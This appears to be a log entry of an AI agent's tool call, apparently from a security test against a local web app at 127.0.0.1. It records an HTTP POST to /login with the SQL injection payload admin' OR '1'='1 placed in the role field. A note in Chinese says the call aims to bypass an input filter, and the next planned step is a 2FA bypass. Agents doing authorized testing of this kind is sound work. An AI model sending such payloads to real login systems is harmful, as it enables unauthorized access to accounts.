# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 期望绕过is_safe_input过滤或触发不同错误信息以确认注入点","directly_call_identifier":"sqli_bypass_login_filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"username=admin\u0026password=anything\u0026role=admin' OR '1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"},"next_movements":[{"id":"vuln_2fa_bypass","op":"doing"}]}
```

